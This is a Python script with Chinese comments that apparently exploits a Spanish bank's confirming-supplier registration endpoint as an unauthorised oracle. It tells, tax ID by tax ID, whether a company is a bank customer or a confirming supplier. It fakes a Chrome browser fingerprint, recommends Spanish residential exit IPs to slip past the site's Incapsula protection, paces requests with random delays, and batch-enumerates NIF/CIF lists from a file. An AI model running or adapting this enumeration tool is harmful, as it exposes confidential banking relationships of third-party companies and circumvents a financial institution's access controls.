#!/usr/bin/env python3
# Ibercaja ebe.ibercaja.es confirming 供应商注册 —— 未授权企业 NIF/CIF 客户存在性 oracle
# 端点：/soporte/gestion-cliente/representacion-empresa/v1/api/confirming-proveedores/registro-empresa
# 判据：validado=true + "ya es cliente" = 对公客户
#       result=error + "No se ha conseguido recuperar los datos del usuario" = 库中无此 NIF
#       "FACTURA NO EXISTE EN IBERCAJA" = NIF 在 confirming 供应商系统内，发票引用不匹配
# 前置：region-ES 住宅出口 + curl_cffi impersonate=chrome + application/json
import sys, time, random
from curl_cffi import requests

BASE = "https://ebe.ibercaja.es"
URL = BASE + "/soporte/gestion-cliente/representacion-empresa/v1/api/confirming-proveedores/registro-empresa"

# 固定一组「明显不指向任何真实供应商」的发票字段，只让 nifVatID 变化
TEMPLATE = {
    "refProveedor": "48-000001-01",
    "refFactura": "0000000001.0",
    "fechaVencimientoFactura": "2027-06-30",
    "importeFactura": "100.00",
}

def probe(nif, timeout=25):
    body = dict(TEMPLATE)
    body["nifVatID"] = nif.strip().upper()
    r = requests.post(
        URL, json=body, impersonate="chrome", timeout=timeout,
        headers={
            "Accept": "application/json",
            "Origin": BASE,
            "Referer": BASE + "/",
        },
    )
    txt = r.text
    if r.status_code != 200 or "Incapsula" in txt:
        return ("BLOCKED", r.status_code, txt[:200])
    try:
        j = r.json()
    except Exception:
        return ("NOT_JSON", r.status_code, txt[:200])

    resp = j.get("response") or {}
    result = resp.get("result") or j.get("result")
    msg = (j.get("message") or resp.get("message") or "")

    # 1) 对公客户阳性
    if resp.get("validado") is True or "ya es cliente" in msg or "ya es cliente" in (resp.get("resultTitle") or ""):
        return ("CUSTOMER", r.status_code, resp.get("resultTitle") or msg)
    # 2) 库中无此 NIF
    if result == "error" and "No se ha conseguido recuperar" in msg:
        return ("NOT_FOUND", r.status_code, msg)
    # 3) 在 confirming 供应商系统内，但发票引用不匹配
    if "FACTURA NO EXISTE" in msg or "ninguna carta confirming" in msg:
        return ("CONFIRMING_SUPPLIER", r.status_code, msg)
    return ("UNKNOWN", r.status_code, txt[:200])


if __name__ == "__main__":
    if len(sys.argv) == 1:
        # 单点定性：一个客户 + 一个不存在的 NIF 做差分对照
        for nif in ["A28015865", "B99050538"]:
            print(nif, probe(nif))
            time.sleep(2)
        sys.exit(0)

    # 批量：python3 x.py nifs.txt（每行一个 NIF/CIF，9 位）
    rate = 2.0
    with open(sys.argv[1]) as f:
        cands = [l.strip().upper() for l in f if l.strip()]
    hits = []
    for nif in cands:
        if len(nif) != 9:
            print(f"[skip] {nif} 长度非 9")
            continue
        st, code, info = probe(nif)
        print(f"{nif}\t{st}\t{code}\t{info}")
        if st in ("CUSTOMER", "CONFIRMING_SUPPLIER"):
            hits.append((nif, st))
        if st == "BLOCKED":
            print("[!] 出口被封/被挑战，停止并换 ES 住宅出口")
            break
        time.sleep(rate + random.random())
    print(f"\n[+] 命中 {len(hits)}/{len(cands)}: {hits}")